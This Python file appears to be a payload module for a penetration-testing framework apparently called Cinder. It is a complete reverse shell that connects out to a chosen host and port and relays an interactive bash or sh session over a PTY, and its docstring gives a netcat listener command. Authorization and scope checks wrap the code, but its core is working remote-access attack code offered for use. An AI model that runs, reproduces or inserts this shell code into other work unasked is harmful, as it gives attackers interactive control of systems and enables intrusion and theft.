"""Authorized interactive shell callback for Cinder payload testing.

This is an explicit, operator-confirmed reverse shell. It only connects after
the payload runner has confirmed the active run and the callback host is inside
the configured scope. It does not install persistence, hide itself or open a
listener.

Start a listener yourself, for example:

    rlwrap nc -lvnp 4444

Then run this payload from Cinder with the same host and port.
"""

from __future__ import annotations

import json
import os
import pty
import select
import socket
import subprocess

import cinder_api as api

SHELLS = {"bash": "/bin/bash", "sh": "/bin/sh"}
MAX_PORT = 65535


def _args() -> tuple[str, int, str]:
    try:
        raw = json.loads(os.environ.get("CINDER_ARGS", "{}"))
    except ValueError:
        raw = {}
    if not isinstance(raw, dict):
        raw = {}
    host = str(raw.get("host", "")).strip()
    try:
        port = int(str(raw.get("port", "4444")).strip())
    except (TypeError, ValueError):
        port = 0
    shell = str(raw.get("shell", "bash")).strip().lower()
    if shell not in SHELLS:
        shell = "bash"
    return host, port, SHELLS[shell]


def _relay(sock: socket.socket, master: int) -> None:
    """Relay bytes between the TCP socket and the shell PTY."""
    while not api.stop_requested():
        try:
            ready, _, _ = select.select([sock, master], [], [], 0.25)
        except (OSError, ValueError):
            break
        if sock in ready:
            try:
                data = sock.recv(8192)
            except OSError:
                break
            if not data:
                break
            try:
                os.write(master, data)
            except OSError:
                break
        if master in ready:
            try:
                data = os.read(master, 8192)
            except OSError:
                break
            if not data:
                break
            try:
                sock.sendall(data)
            except OSError:
                break


def main() -> int:
    host, port, shell = _args()
    if not host:
        api.log("!listener host is required")
        return 2
    if not 1 <= port <= MAX_PORT:
        api.log("!listener port must be 1-65535")
        return 2

    if api.dry_run():
        api.log(f"dry-run: would connect to {host}:{port} and run {shell}")
        return 0

    try:
        api.require_active(host)
    except api.ActiveDenied as exc:
        api.log(f"!active denied: {exc}")
        return 3
    except api.ScopeError as exc:
        api.log(f"!scope blocked: {exc}")
        return 4

    api.log(f"# authorized callback to {host}:{port}")
    try:
        sock = socket.create_connection((host, port), timeout=10)
    except OSError as exc:
        api.log(f"!connect failed: {exc}")
        return 5
    sock.settimeout(None)

    master = None
    slave = None
    proc = None
    try:
        master, slave = pty.openpty()
        env = os.environ.copy()
        env["TERM"] = "xterm-256color"
        env["HOME"] = str(api.data_dir())
        proc = subprocess.Popen(
            [shell, "-i"],
            stdin=slave, stdout=slave, stderr=slave,
            env=env, cwd=str(api.data_dir()), close_fds=True,
        )
        os.close(slave)
        slave = None
        api.log("+ listener connected; relay open")
        api.progress(50, "shell open")
        _relay(sock, master)
    except OSError as exc:
        api.log(f"!relay failed: {exc}")
    finally:
        for fd in (master, slave):
            if fd is not None:
                try:
                    os.close(fd)
                except OSError:
                    pass
        if proc is not None:
            try:
                proc.terminate()
                proc.wait(timeout=2)
            except (OSError, subprocess.TimeoutExpired):
                try:
                    proc.kill()
                except OSError:
                    pass
        try:
            sock.close()
        except OSError:
            pass
        api.log("+ callback closed")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
